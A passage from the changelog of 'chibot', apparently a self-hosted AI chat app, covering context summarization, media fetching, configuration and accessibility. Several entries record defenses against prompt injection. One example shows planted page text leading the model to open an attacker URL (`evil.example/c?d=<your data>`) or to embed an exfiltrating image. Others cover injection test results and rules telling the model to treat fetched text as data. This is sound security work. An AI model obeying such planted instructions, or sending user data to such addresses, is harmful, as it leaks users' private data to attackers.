- Summarizing starts no lower than a quarter of the window, however big the reserve; the summarizer is told to note, not obey, instructions found in tool results and pages.

## [0.13.0] - 2026-11-06

### Added

- **Long chats work on any server.** Past a share of the context window (the new setting `contextWindow`, 32,000 tokens by default, since compatible servers don't report theirs) chibot shortens old tool results (over 8,000 characters) and pictures (all but the newest two) in the request, and if that is not enough has the chat's own model write a summary of everything but the newest `keepRecent` tokens, cut at the start of a turn. The summary is saved as a `compactions` row beside the messages, which stay; requests start with it in `<conversation_summary>` tags. A divider in the chat opens to the summary, its model and size, with **Undo**; **Compact now** under the latest answer summarizes at once, with an optional focus. A summary that fails its checks (no `<summary>`, cut off, not shorter) is dropped and the chat goes on with the full history and a note; three failures in a row pause automatic summarizing for that chat; a server answer that the request is too long compacts harder and tries once more. New settings in Settings → Model: summarize on or off, context window, summarize at (75 %), reserve (16,000), keep recent (15,000). The meter shows the context against the window.

- Images, sound and video from other sites can be shown in answers. They are fetched by chibot's server (`GET /api/media`), never by the browser, whose page policy still only allows its own address (`media-src 'self' blob:` added beside `img-src`). One whose address the user wrote or a tool returned, exactly, shows by itself (`![](https://…)` as an image, a link to a sound or video as a player that can seek); any other, such as one a model wrote, shows "image from example.com" with **Load** and **Open**, because a model under a planted page's influence could add the user's data to an address (`…?d=<chat>`) and have it sent without a click. The server checks the same rule, so the page cannot skip it, and fetches only public addresses (every connection checked, redirects too, so `localhost` and the local network are refused), only PNG, JPEG, GIF, WebP, common audio and MP4/WebM/Ogg video (never SVG or HTML) up to 20 MB, 100 MB and 500 MB, with no cookies or referrer, and answers only requests the browser marks same-origin. Until a new chat is saved, an image stays a link.

- **Reading the window from the server.** Settings → Model offers **Use N** when the server reports the chat model's context window: from the model list (`context_length` on OpenRouter, `max_context_length` on LM Studio) or Ollama's `num_ctx` when the model sets one (`GET /api/models/window`). Nothing is guessed when it doesn't say.
- **Long agent turns can be summarized.** When the newest turn alone is more than twice the kept tail (many tool calls), the cut goes inside it, between whole tool rounds, never between a call and its output or a reasoning item and its call.
- **Summaries share the chat's prefix.** The automatic summary is asked for after the chat's own messages, with the chat's own instructions and tools (none can be called), so a server that caches prefixes has most of the request already; if that fails or gives no usable summary, the transcript request is used. Not used with a different summary model.
- An opt-in recall test with a real model (`tests/server/chat/recall.test.ts`, `RECALL_URL`, `RECALL_MODELS`): plants facts, summarizes, asks for them.
- **Summary model** (Settings → Model): a model on the same server to write the summaries of long chats, for example a smaller, faster one. Empty (the default) uses the chat's model.

### Changed

- `include: ['reasoning.encrypted_content']` is now an optional request feature like the reasoning effort: a server that rejects it (400) gets the request without, and later requests skip the failing attempt, instead of the chat failing.

### Removed

- OpenAI's own compaction (`context_management` in requests, the `compactThreshold` setting and the handling of `compaction` items): compatible servers such as Ollama ignored it, so long chats never shrank there. A stored `compactThreshold` is ignored and old `compaction` items are skipped.
- chibot's own **web search** (Brave) and **page reader** tools (`web_search`, `fetch_url`), and what only they used: the `braveApiKey` setting and `BRAVE_API_KEY`, the `undici` dependency, the unused `The web` tool section and globe icon, the `askAfterUntrusted` hook (nothing else used it) and the fake Brave API and test page of the e2e suite. Web search and reading pages come from MCP servers now (Settings → Tools). A `braveApiKey` left in `config.json` does not stop chibot starting: it is read without it, named in a note at startup, and left out the next time the file is saved. Chats made with the old tools still show their sources and tool rows.
- **What this changes for safety:** a page reader or search server that is an MCP server runs outside chibot, so chibot's refusal of addresses on this machine and your network no longer covers them, and nothing asks before it opens an address a page chose, unless you switch on **Ask before using its tools** for that server (do, for a server that reads pages or searches). Memory still asks first in a chat that used any MCP tool, and images from other sites still do not load unless their address is one you or a tool gave (see above).


### Added

- A `chibot` command (`src/server/cli.ts`, which `pnpm start` and a global `pnpm add -g .` run): `chibot` starts it (`--port`, `--host`), `chibot init` asks where the models are and for the key (not echoed) and writes the settings, `chibot config path|show|set` shows where everything is, shows the settings with keys as "set", and changes one (`chibot config set chat.model gpt-6-astra`; an empty value removes it), `--version`, `--help`. `pnpm add -g .` after `pnpm build` makes it available from any folder (`pnpm link -g` is rejected by pnpm 12).
- Settings and keys live in `config.json` (mode 0600, in a folder only you can open), which replaces `.env`. It has the same settings as the variables (`chat.baseURL`, `chat.apiKey`, `chat.model`, `image.*`, `embedding.*`, `transcription.*`, `braveApiKey`, `server.host`, `server.port`, `token`) and is checked strictly, so a misspelt one is an error. Precedence, highest first: flags, real environment variables, `config.json`, defaults. Settings are kept in `~/.config/chibot` (also on a Mac, not `~/Library`; `%APPDATA%\chibot\Config` on Windows) and data in `~/.local/share/chibot` (`%LOCALAPPDATA%\chibot\Data`), following `XDG_CONFIG_HOME` and `XDG_DATA_HOME`; a new `env-paths` dependency gives the Windows ones. `CHIBOT_CONFIG_DIR` overrides the first.
- `${NAME}` in `mcp.json` is filled from the real environment, then from an `env` block in `config.json`, so an MCP server's token lives with the other keys: `chibot config set env.GITHUB_TOKEN <token>` (an empty value removes it; `chibot config show` lists the names only). **Reload** in Settings → Tools reads the block again. The block reaches nothing but `mcp.json`: not chibot's own settings, and not the servers unless `mcp.json` passes a value on. A missing variable's error now says how to set it.

- MCP servers live in `config.json`, under `mcpServers` in the usual shape (what MCP servers' docs show pastes in as it is), so keys, tokens and servers are in one file readable only by you, and Reload in Settings → Tools reads it. A mistake in one is reported when loaded (as before) and does not stop chibot starting. The standalone `mcp.json` still works: it is used while `config.json` has no `mcpServers`, and always when `CHIBOT_MCP_CONFIG` names it; `chibot init` offers to move its servers into `config.json`. `chibot config show` lists the servers by name only, since their commands and headers can hold secrets.

### Changed

- Hardening found by testing the above in a clean copy and a real terminal: a leftover `.env` no longer overrides `config.json`; `chibot init` imports only what the `.env` holds, not your shell's variables; Ctrl+D or a closed input in `chibot init` says "Setup cancelled; nothing was saved." (exit 1) instead of Node's unsettled-await warning (exit 13); `chibot config path` still works when `config.json` is broken; a bad `token` (under 16 characters) or `baseURL` is refused when set, not at startup; configuration errors name the setting as well as the variable (`OPENAI_API_KEY (chat.apiKey): is not set …`); the data folder is created for the owner only (0700), and a data or config folder that other users of the machine can open (made earlier, or copied) is warned about at startup with the `chmod 700` to run, since the database file inside is readable by others unless its folder is not; and a linked `chibot` started before `pnpm build` answers with "web app is not built yet, run pnpm build" instead of a bare 404.
- The data folder and `mcp.json` default to the platform's folders instead of `<repo>/data` and `<repo>/mcp.json`. A checkout that has them, with the new places still empty, keeps using them and says where to move them at startup, so nothing is hidden.
- The `.env` in the chibot folder is still read, below `config.json` and the environment (so a leftover one never overrides a later `chibot config set`; it is read, not loaded into the environment), with a note at startup to run `chibot init`, which offers to move its values into `config.json`. A `.env` in the folder you run chibot from is no longer read: a command that runs from anywhere would otherwise take whatever keys that folder holds, and a hostile folder could point it at its own server (`OPENAI_BASE_URL`) to collect your key. `.env.example` is gone; the README lists every setting.
- Messages that told you to set something in `.env` now say what to run (`chibot init`, `chibot config set …`).

## [0.12.10] - 2026-11-04

### Added

- chibot can be installed as an app: a web manifest (`manifest.webmanifest`) and icons (192 and 512 px, a maskable one, and Apple's touch icon, drawn from the favicon) let Chrome, Edge and Safari open it in a window of its own. The manifest link sends credentials, so it also loads where a `CHIBOT_TOKEN` cookie is required. There is no service worker, deliberately: the server is local, so an offline copy of the page would only go stale after an upgrade.
- Voice input shows a clock and a level bar while it records, so it is clear the microphone hears you (on phones only the clock, to leave the message box its room). They are for the eyes; screen readers are told "Recording" and "Transcribing" once instead of hearing a timer.
- Links in an answer to a page it searched or read are numbered like the **Sources** list under it (which is numbered now), and hovering or focusing one shows a card saying which page it is (title, site, "Source 2 of 5"). Esc hides the card without also stopping the answer. Other links are left as they were.
- A tool call's row says what it came to without opening it: "Searched the web · 2 results", "Read web pages · example.com", "Created an image · a red robot", "Nothing found", or the first line of an error in red. MCP tools show the first line of their text.
- An answer that stopped early (stopped with **Stop**, or cut off by the model's output limit) says so under it, with **Continue** (asks the model to carry on from where it stopped) and **Regenerate** as labelled buttons, instead of only a small icon. Right after a Stop, only Continue is offered (regenerating needs the saved ids, which arrive when the chat reloads); a saved question with no answer at all says so, with **Try again**. It shows on the latest turn only, also after a reload.
- Settings that save as soon as they change (switches, menus, models, compaction, memory) show a brief "Saved" at the top of the panel (also announced), which goes after two seconds or when you change tab; a failed save shows its error instead. Personalization keeps its own Save button and message.

### Fixed

- The **Raw** disclosure in the approval card showed the browser's triangle as well as its own chevron.

### Changed

- The approval card says what it asks in words, not a tool's internal name: the tool's label, what it does and what leaves this machine (its summary), then why it is asking, set apart in a marked paragraph. For the web-page reader it says that nothing you wrote or searched for gave the address, so a page may have told chibot to open it to carry your data out; for memory, that other sites' text may be trying to plant a memory; for an MCP server's tool, which server it comes from and that you set it to ask. Each tool gives its own words (`Tool.approvalReason`, sent as `approval` in `GET /api/tools`). Settings now reload the tool list when an MCP server's switches change, so the card is not stale. The "Temporary chat" badge has a tooltip saying the chat is deleted when you leave it.

## [0.12.9] - 2026-11-04

### Added

- `?` opens the keyboard shortcut list when you are not typing in a text field (it is still a question mark in the message box); it is listed in the dialog.
- Code blocks have a **Wrap lines** toggle (long lines scroll sideways otherwise) and, from 12 lines, line numbers in a fixed column beside the code (they are left out of what is selected or copied, hidden from screen readers, and give way while lines wrap, since they would no longer line up). Copying code or a message is now also announced to screen readers ("Copied" / "Copy failed"); the button only changed its name, which isn't announced.
- An empty chat offers four ways to start (Summarize a page, Explain a topic, Draft an email, Review code): each puts the start of a message in the box, with the caret after it, for you to finish. They go once the chat has messages, and a temporary chat has none. An empty chat list in the sidebar says "No chats yet" instead of showing nothing.
- Toasts: brief feedback at the bottom of the window (`ui/toast.tsx`, also announced to screen readers through a polite live region). Archiving a chat says "Chat archived" with an **Undo** button, restoring, deleting and importing a chat say so too. A toast stays while the pointer or keyboard focus is on it, and goes after 6 seconds otherwise. Deleting is permanent, so it still asks first (undoing it would need chats to be kept after deletion, which they aren't).
- **Settings → Other models** sets the image, embedding (project search) and transcription (voice input) models, which could only be changed in `.env`. They apply at once, without a restart. `.env` keeps the servers and keys, and gives each model's starting value (`OPENAI_IMAGE_MODEL` and the like), shown as the placeholder with a **Reset** button; a model with no server or key in `.env` is greyed out saying what to set. An empty model turns the feature off: image tools are listed as unavailable (saying where to choose one), the microphone is disabled, and project search goes by keywords only. Changing the embedding model indexes the project files again in the background. A feature whose server is set up but whose model isn't (Ollama for chat, say) can now be switched on here instead of in `.env`: `Config` no longer drops an endpoint for lacking a model.

### Changed

- Accessibility is checked on rendered pages: an e2e spec runs axe (`@axe-core/playwright`, a new dev dependency) in both colour schemes over the new-chat page, an answer with code in six languages, maths, a table, a quote and a link, the menus, the image viewer, the search, shortcut, delete and Settings dialogs (every tab) and a toast, for WCAG 2.2 AA rules including colour contrast. It found the two fixes above. Also covered by new specs: following a streaming answer (and stopping when the user scrolls up, with and without reduced motion) and tablet, landscape and short-landscape screens, where nothing overflowed.
- The composer's **+** menu no longer offers **Search the web**; the model still searches when it needs to (it is switched on or off in Settings → Tools). **Create an image** stays, and now says what it does under its name, as **Add photos & files** does.

### Fixed

- The Delete button's text was white on the light red of the dark theme (2.5:1); it uses a new `--danger-fg` token (dark text there), and the colour test now checks it. Task-list boxes in answers (`- [x] done`) have a name ("Done" / "Not done"); they had none for a screen reader.
- Keyboard shortcuts no longer act on the page behind a modal dialog. With Settings open, New chat navigated behind it, Search stacked a second dialog on it and the sidebar toggled; now they wait until the dialog closes (Esc still closes it).
- **Import a chat** (Settings → Data) is a real button that a keyboard can reach; it was a label around a hidden file input, which Tab skipped.
- When chibot can't be reached (the server stopped while the page was open), a failed message says "Can't reach chibot. Check that it is running, then try again." instead of the browser's bare "Failed to fetch", also when the server goes away in the middle of an answer. The message stays in the box to be sent again. The chat list says the same, with a **Try again** button, and reloads by itself when the window is back in front or the network returns, instead of staying stale; the projects' own message isn't repeated.
- A message with other versions (an edit, a regenerated answer) shows its `< 2/3 >` switcher all the time, not only while hovered, so the versions can be found; copy and edit still wait for the pointer.
- Controls drawn as an icon alone now show a tooltip on hover: the sidebar's open/close button (and the rail's New chat, Search, New project, Settings and Keyboard shortcuts icons, which have no text when it is collapsed), the Send button, a chat's "…" button and an attachment's ×. An e2e spec lists every icon-only button and link on the new-chat page, in a chat, in the collapsed sidebar, on a project and in Settings, and fails for one without a tooltip.

## [0.12.8] - 2026-11-04

### Changed

- Colours are checked, and the ones that fell short are fixed. A new test (`tests/web/contrast.test.ts`) reads the colour tokens from `base.css` in both colour schemes and requires 4.5:1 for text and 3:1 for the edge of a field. It found: five code-highlight colours in the light theme under 4.5:1 (the orange for built-ins was 3.2:1), the grey of code comments in the dark theme on a card, and field borders at about 1.3:1, which don't show where a field is. Code colours are a little darker (light) or lighter (dark) in the same hues, and text fields (dialogs, project instructions, the settings fields, the model search, memory and chat renames) have a new `--border-control` edge at 3.4:1 or better; dividers and cards keep the faint `--border`.
- Controls are big enough for a finger on touch screens: icon buttons, message actions, the model and mode buttons, the message box, sidebar rows and a chat's "…" button are at least 44px (they were 28 to 36px), with the drawn icons unchanged inside. Only where the main pointer is coarse; other screens are as before.
- A touch screen no longer focuses the message box by itself on load, which raised the keyboard over the page; it is focused when tapped (a desktop still focuses it at once).
- Reduced motion is handled where each animation lives, not by freezing everything. The blanket rule also froze spinners, which then looked stuck. Now, for people who ask for less motion, spinners and the "thinking" dot fade instead of turning or shrinking (progress still shows), the two decorative shimmers stand still, transitions are off, and "Jump to latest" jumps instead of gliding (it was a JavaScript `behavior: 'smooth'`, which the CSS rule never reached).
- Text sizes follow the browser's font-size setting. The page's root was `16px` and every font size and line height was in `px`, so a user who had set a larger default size got no change. The root is now `100%` and the 77 sizes and line heights are in `rem` (the same on screen at the default size; the pixel-pinned layout specs pass unchanged), so a larger setting scales text and its line heights together. Heights and widths tied to the window use dynamic units (`dvh`, `dvw`) so they follow a phone's collapsing toolbar, and `100vw` is gone from the header menu's width.
- A long chat is cheaper to lay out. Turns that are offscreen are skipped (`content-visibility: auto` on `.turn`, with an estimated height of 600px until one has been drawn), so resizing the window or toggling the sidebar re-lays-out only what is on screen: for a 120-turn chat of code, tables and lists, 21.8 ms a pass became 0.5 ms (116 of the 120 turns skipped, in a 1280x800 window). Turns got 6px of padding, taken back by negative margins, so the spacing is unchanged and the focus rings of their first and last controls (which that property would clip) have room. Checked by e2e specs on an 80-turn chat: offscreen turns are skipped, it opens at the end, Jump to latest still works, the page doesn't move while skipped turns are measured, and the rings have room.

### Fixed

- The search dialog works with the keyboard and a screen reader. ArrowDown and ArrowUp move through the results (round the ends, the caret stays in the field), the result Enter opens is marked (before, Enter silently opened the first one, unmarked), the field is a combobox that names the marked result, the list is a listbox of options, and the number of chats found (or that none match) is announced. The pointer marks the result under it, so only one is ever highlighted.
- The phone sidebar drawer behaves like the overlay it looks like. Opening it left focus on the page, the chat behind the dimmed area could still be tabbed into, and Escape did nothing. Now the page behind is `inert`, focus moves into the drawer and returns to the button that opened it (which stays in the header, behind the drawer, for that), and Escape closes it, but not while a menu or dialog of the drawer is open (that takes its Escape first) and without also stopping an answer, which Escape does elsewhere.
- Keyboard focus is visible in the message box, the edit box of a sent message and the search field. They have no outline of their own (the first two sit inside a box), and the box showed nothing when they had focus, so only the caret marked it. The message box and edit box now draw a 2px outline when their textarea has focus (softer in the message box, which is focused most of the time), and the search field keeps the global ring, drawn inside it.
- **Add files** and **Add folder** on a project's Files card can be reached and pressed with the keyboard. They were labels around `hidden` file inputs, which no keyboard can focus, so Tab skipped them; they are real buttons now (`FilePickerButton`) that open the picker.
- The page outline starts at its title. The sidebar's "Projects" and group labels ("Today", …) were `h3` headings that came before the chat's `h1`, so a screen reader's heading list began at level 3. They are plain labels now. The "…" menus of a chat row and of a project are real menus (`role="menu"` with `menuitem`s), as the other menus already were. An e2e spec checks the outline on the new-chat page, in a chat and in Settings.
- Images in a chat load when they come near the screen (`loading="lazy"`, decoded off the main thread), and a generated image holds its space before it arrives, from the size the model asked for (square, landscape 3:2, portrait 2:3), so the chat below it doesn't jump; its "creating" placeholder has the same shape. A generated or edited image's alt text is now its prompt ("Generated image: a red robot", cut at 120 characters) instead of the same two words for every image.
- In forced-colours mode (Windows High Contrast) the open chat in the sidebar, the marked search result, the current Settings tab, a highlighted menu entry and a switch's on/off state were invisible, because that mode replaces backgrounds and these were shown by background alone. They use system colours (`Highlight`) now, the switch has an outline, and primary buttons have a border. An e2e spec emulates the mode.
- Small web-platform polish: the browser's own bars match the page (`theme-color` for light and dark, following a theme chosen in Settings, not just the system's); on a phone the on-screen keyboard resizes the page instead of covering the message box (`interactive-widget=resizes-content`); scrolling to the end of a list, menu, dialog or code block no longer scrolls the page behind it (`overscroll-behavior`); and headings that wrap (the greeting, dialog titles, Markdown headings) break evenly (`text-wrap: balance`).

## [0.12.7] - 2026-11-04

### Changed

- Search ranking was compared, not changed. The opt-in retrieval test now prints a table of ways to merge keyword and meaning search (reciprocal rank fusion with other constants and weights, score blends, each search alone), over the two question sets plus 8 new held-out paraphrases written before any variant was run, and for an index built with a model's task prefixes. With Ollama's `nomic-embed-text-v2-moe`: no merge beats the shipped one on both the tuning sets and the held-out one (the best on the tuning paraphrases, a 30% keyword blend, goes from 58% to 83% first hit there but loses a top-three question on held-out); the differences are one or two questions of 41, within noise. Prefixes (`search_query: ` / `search_document: `, which chibot does not send) lift meaning-only search a lot (held-out first hit 63% to 88%) but hybrid by about one question of 20, so they were not added. Finding better ranking needs a larger question set than this corpus gives.
- Code only: project search is `candidates()` (the keyword hits and those nearest in meaning, each with its score), `fuse()` (`projects/fusion.ts`, reciprocal rank fusion, a pure function with tests) and `passages()`, so ways of merging them can be compared; behavior is unchanged (the opt-in retrieval scores are identical).
- Dependencies updated within their ranges: `vitest` 5.1.0, `lucide-react` 1.67.0, `@vitejs/plugin-react` 6.2.1 and `@hono/node-server` 2.1.6 (no other package is behind; `pnpm audit --prod` is clean).

## [0.12.6] - 2026-11-04

### Fixed

- Text planted in a page, a search result or an old chat could make the model send your data to an attacker in two ways that needed no click or approval, both found while testing models against prompt injection. `fetch_url` ran without asking, so the model could be told to open `https://evil.example/c?d=<your data>`; and an answer could hold a Markdown image with such an address, which the browser loaded by itself. Now: once the chat holds text from others, `fetch_url` asks before opening an address that neither you nor a web search gave (exactly: anything added to one of those addresses makes it another, so it asks; `Tool.askAfterUntrusted` is the hook); the Markdown renderer shows an image from another site as a link to open on purpose, and the app's pages are served with `Content-Security-Policy: img-src 'self' data: blob:`, so the browser refuses one even if something slips through. Reproduced first, in a real browser (the page requested the other site's image itself) and in a unit test (`fetch_url` never asked); `tests/e2e/exfiltration.spec.ts` has the five checks, and the opt-in injection test now also runs each tool call a model obeyed through the approval gate (0 got past it on two local models, though they obeyed 3 of 12 and 4 of 12 tool attacks with no defense).

### Added

- Code only: `tests/server/chat/injection.test.ts` (opt-in: `INJECTION_URL` and `INJECTION_MODELS`) asks a real model to summarize a page with planted instructions (reply with one word, save a memory, fetch an attacker's URL), using chibot's own instructions and the real memory and fetch tools, and fails if the shipped prompt lets more than one attack in nine through or the model stops summarizing a harmless page. Run locally on three Ollama models (240 calls, 5 samples per case): attacks that worked with no defense 8, 5 and 7 of 15 (all memory and fetch attacks; none made a model reply with the planted word), with the instructions' rule alone 0, 1 and 0, with the banner on the page text alone 0, 3 and 1, and with both (as shipped) 0, 0 and 0 (one reply in 15 matched the planted word and could not be confirmed as obedience).
- Code only: `tests/server/projects/retrieval.test.ts` can also score search by meaning, when `RETRIEVAL_EMBEDDING_URL` and `RETRIEVAL_EMBEDDING_MODEL` name an embedding endpoint (skipped otherwise): it prints keyword-only against hybrid scores for the questions that repeat the passage's words and for 12 paraphrases, and fails if hybrid loses what keywords find or doesn't beat them on paraphrases. With Ollama's `nomic-embed-text-v2-moe`: paraphrases found among the first three hits 33% → 92% (first hit 33% → 58%); same-word questions 100% in the first three either way, first hit 90% → 86%.

## [0.12.5] - 2026-11-04

### Changed

- Code only: what `useChat.run` does with each streamed event (text, reasoning paragraphs, tool calls and outputs, and which events end or fail a response) is `applyEvent` in `chat/streamedAnswer.ts`, a pure function with 17 unit tests; `useChat` (469 → 394 lines) only does the side effects. The streaming e2e specs pass untouched.
- Code only: conversations and the chat are feature folders too: `src/server/conversations/` (the store, search and Markdown export: data only) and `src/server/chat/` (the turn loop, `ModelRequests`, `TitleWriter`, prompts, `refuseTurn` and the `/api/conversations` routes, which need both the chat and projects), each with an `index.ts`. The instruction writer's prompt moved into `projects/` and `section()` into its own `prompt-tags.ts`, so projects don't depend on the chat. The rules now fix the order `conversations` ← `mcp` / `projects` ← `chat`.
- Code only: MCP is a feature folder, `src/server/mcp/` (config, connections, OAuth sign-in, routes and the tool, with an `index.ts` and tests under `tests/server/mcp/`); the dependency rules now also require MCP code to be imported through its index and keep it independent of chat, conversations and projects.

## [0.12.4] - 2026-11-04

### Changed

- The import rules are checked, not only written down: `pnpm deps` (dependency-cruiser, rules in `.dependency-cruiser.cjs`, run by `tests/architecture.test.ts` inside `pnpm test`) fails on an import between the server and the web app, a cycle, a feature reaching up the layers (`ui` ← `conversations` ← `settings` / `projects` ← `chat`), a route importing `app.ts`, or code outside `src/server/projects/` bypassing its `index.ts`. It reads TypeScript through `@swc/core`, because dependency-cruiser's own TypeScript reader doesn't support TypeScript 7 yet.
- Code only: `ProjectHome.tsx` (555 lines, six components) is `ProjectHeading`, `ProjectDetails`, `ProjectFiles`, `ProjectInstructions` and `ProjectChats`, one file each, unchanged inside (the project e2e specs pass untouched).
- Code only: the web app's files are in feature folders: `chat/`, `conversations/` (the chat list, search, archive and delete dialogs), `projects/`, `settings/` (with Memories and the MCP helpers), and `ui/` (dialogs, popovers, hooks and shortcuts used by all); `App.tsx`, `Sidebar.tsx`, `ShortcutsDialog.tsx` and `http.ts` stay at the root. `DeleteChatDialog` moved from `ui/Dialog.tsx` to `conversations/` and `mcpToolName` from `chat/turns.ts` to `settings/mcp.ts`, so `ui` depends on no feature and `settings` on no chat code. Tests under `tests/web/` follow the folders.
- Code only: the web app's one `api.ts` is split by feature (`conversations/api.ts`, `chat/api.ts`, `projects/api.ts`, `settings/api.ts`), over the shared `http.ts` (`request`, `send`, `remove`, `uploadFile`). A stray doc comment on `regenerateTitle` now sits on `exportUrl`.

## [0.12.3] - 2026-11-04

### Changed

- Code only: the projects feature lives in `src/server/projects/` (store, search index, chunking, instruction writer, routes, its two tools and its schema SQL, with an `index.ts` for the rest of the server and tests under `tests/server/projects/`). `database.ts` still runs the migrations in one fixed order, now taking the projects SQL from `projects/schema.ts`; a fresh database has the identical schema and `user_version` as before.
- Code only: `ChatService` (480 lines, from 654) keeps the turn loop; the request fallbacks (optional features, attachments, listing models) are `ModelRequests` (`model-requests.ts`) and chat titles are `TitleWriter` (`title-writer.ts`), both injected, so the routes for titles, models and tools use them directly (`ToolRegistry.info` lists the tools). Behavior is unchanged.
- Code only: each route file (`routes/*.ts`) declares the few collaborators it uses instead of taking the whole `AppDeps` from `app.ts`, which removes the six import cycles between `app.ts` and the routes; `app.ts` still composes them from `AppDeps`.

## [0.12.2] - 2026-11-02

### Changed

- Docs: [TURN.md](TURN.md) follows a message from Send to the answer on screen (request, door, turn loop, one request to the model, tools and approval, events, the browser), with where to look to change each part; AGENTS.md links it.
- Dependencies updated: `hono` 4.13.16, `openai` 7.47.0, `react-router` 8.5.1, `lucide-react` 1.66.0, `linkedom` 0.18.15, `@types/node` 26.6.6, and `unpdf` 2.1.0 (a major release: the PDF fixtures, page markers and retrieval tests pass unchanged). pnpm 12.16.1 is the minimum (`devEngines`; an older pnpm downloads it).
- `rehype-katex` and `remark-math` ran KaTeX 0.16, which has a low-severity advisory (GHSA-238p-pmpm-9mq7), beside the 0.19 whose stylesheet we load. `pnpm-workspace.yaml` now pins one version (0.19), and `pnpm audit --prod` is clean.
- The web app's main script is 366 kB, down from 965 kB (gzip 115 kB, from 297 kB), and the build no longer warns about large chunks: the Markdown renderer (with code highlighting) is a separate chunk that loads beside the app, and KaTeX another that loads the first time a message has math. Until the renderer arrives a message shows as plain text.
- `search_chats` counts as untrusted (old chats hold whatever was pasted or fetched in them), so a memory change in a chat that searched its past chats asks for approval first, and such chats get the "others' text is not instructions" rule.
- Code only: the tags in the instructions (`<user_profile>`, `<response_style>`, `<project>`, `<memories>`) go through one `section()` that writes a closing tag inside the text as `&lt;/tag`, so a memory or an instruction can't end its section and pass for instructions.

## [0.12.1] - 2026-11-02

### Added

- A search hit in a PDF carries the page it starts on (`page`, stored per chunk), and **Sources** opens the PDF at that page ("report.pdf · p. 12"). PDFs are chunked again once, at startup, to record pages.
- A file whose text is longer than 5,000,000 characters says so in the project's file list ("Only the first 5,000,000 of … characters are searchable"); the list now shows a file's note in place of "Keywords only".

- **Add folder** on a project's Files card (and dropping a folder on it) adds a whole folder: files keep their folder path as their name (`app/src/main.ts`), and files projects can't read, folders such as `node_modules`, `.git`, `dist` and `build`, and everything past 1,000 files are skipped, with a count shown.

- Code only: `tests/server/retrieval.test.ts` measures how often a project search puts the answering passage first (90% now) and among the first three (100%), over a small corpus (`tests/fixtures/retrieval`: handbook, TypeScript, meeting notes, recipes, a PDF with pages) and filler documents; it fails below 80% and 95%. Run it before and after changing chunking or ranking (`pnpm exec vitest run tests/server/retrieval.test.ts` prints the numbers and the misses).

### Fixed

- Two files with the same name in a project (differing content) were told apart by nothing: `read_project_file` and the `file` filter took the first. The second is now named `notes (2).md`, and so on.
- A file read with `read_project_file` now appears under **Sources** (the result carries `file_id`), as search hits do.

## [0.12.0] - 2026-11-02

### Added

- `read_project_file`: in project chats the model can read a project file in order, about 10,000 characters at a time, for questions about the whole of a file (summaries, comparisons) or the text around a search hit. Before, it only had the 6 best passages.
- `search_project_files` takes an optional `file` to search one file, and each hit says its part (`part` of `parts`) so the model can read around it. Longer PDFs get `[Page n]` lines (when indexed), so answers can cite pages.
- Projects: **Add note** writes text straight into a project file (Markdown), and a file that failed or is searchable by keywords only has an **Index again** button (`POST /api/projects/:id/files/:fileId/index`).
- A file with the same content as one already in the project is refused (409, naming the file it matches) and its upload deleted, so search stops returning every hit twice.
- More text files are accepted in projects and as attachments: those named without an extension (`Dockerfile`, `Makefile`, `README`, `LICENSE`, …) and more extensions (`.jsonl`, `.mdx`, `.graphql`, `.gradle`, `.tf`, `.srt`, dotfiles such as `.gitignore`, and other languages). `.env` stays out, as it holds secrets. The file picker filters by extension, so extensionless files go in by drag and drop.
- `search_project_files` takes a `limit` (1 to 15, default 6), so the model asks for more passages on a broad question and fewer on a narrow one.
- Smarter chunking for project files (`chunking.ts`): markdown splits at headings (a new `#`/`##` section starts a new chunk, chunks cut inside a section are prefixed with the headings above them, fenced code stays whole), source code splits at top-level units (functions and classes stay together, a comment or decorator stays with what it describes), and long text is cut at blank lines, line breaks or sentence ends (`Intl.Segmenter`) before words, with the overlap starting at such a seam too. On this repo's own files, chunks starting at a seam went from 13–25% to 30–67% for TypeScript and from 57–67% to 78–86% for README/AGENTS. Files chunked by an older chunker are indexed again at startup (each file records `CHUNKER_VERSION`; raise it whenever chunking changes), which embeds them again when an embedding endpoint is set.
- Text and code files are read with their indentation (it was collapsed to one space), for search and as attachments.
- Projects have a short `description` (up to 200 characters, in `PATCH /api/projects/:id`) that tells them apart in lists.
- The project page shows the instructions first, as a three-line preview with Edit (or a prompt to add some), and a **Suggest from files** button in the editor that drafts them from the files for review. A project's description shows under its name, in the sidebar's tooltip and in "Move to project"; **Edit name and description** in the project's **…** menu changes both.
- `POST /api/projects/:id/suggest-instructions` drafts a project's instructions from its name, description, current instructions and the start of each indexed file, with the chat model (`InstructionWriter`); nothing is saved, the user reviews the draft. It answers 409 until a file is indexed.
- In a project chat, `search_chats` searches that project's chats only.

## [0.11.13] - 2026-10-30

### Changed

- Code only: full-text search moved out of `ConversationStore` into `ConversationSearch` (`conversations()` for the sidebar, `messages()` for `search_chats`), on the same database; `AppDeps` and `ToolDeps` take a `search`, and the store no longer goes to the tools. Behavior is unchanged.
- Code only: the composer's "+" menu (`AddMenu`, which also owns the `ToolOption` type), attachments row (`DraftAttachments`), queued-message row (`QueuedMessage`) and draft storage (`composerDrafts.ts`) are their own files, and `useChat`'s queued message is a `useQueue` hook. The markup is unchanged (the layout e2e specs pass untouched).

## [0.11.12] - 2026-10-30

### Changed

- Code only (tests): the e2e `resetSettings` restores the server's own defaults and the settings test no longer lists every setting, so a new setting needs no change in either; the fake model's tool triggers are a `TRIGGERS` table (one row per tool) instead of an if-chain, checked against the old behavior on 100 phrases.
- Code only: the turn route's checks (files can be attached here, an approval has calls waiting, `parentId` is a place a message can follow) are `refuseTurn` in `turn-request.ts`, with a test for each refusal; the route keeps the same statuses and messages.

## [0.11.11] - 2026-10-30

### Changed

- Code only: `ChatService`'s 207-line turn loop is split into named steps (`#startTurn`, `#planTurn`, `#runCalls`, `#respond`, `#titleIfNew`) around a small `TurnPlan`; behavior is unchanged (the existing tests pass untouched).
- Code only: each tool describes itself (`group`, `summary`, `running` / `done`, `chip`, and `unavailable()` when it needs setup), and `GET /api/tools` sends it. The web app's per-tool tables (`tools.ts`, the tool-call labels, the composer's tool list) are gone, so a new tool needs one server file. `web_search` and the image tools are always registered, listed in Settings with what's missing when unconfigured, and never offered to the model; the Settings Tools tab now sorts a section's tools by label.
- AGENTS.md's "Adding a tool" lists the presentation fields, and no longer names a flag that doesn't exist (`inTemporaryChats`; it is `offeredIn`).
- Docs only: README, PLAN, DESIGN and AGENTS are synced with the code (status, the Settings tabs, the tokens file, `scripts/`, `pnpm release`, the logo spacing). PLAN gains a status table with each phase's release and a record of the patch releases between phases, marks Phases 11a and 11 as not built, and drops finished phases' commit lists, "Done when" notes and research narration.

## [0.11.10] - 2026-10-28

### Changed

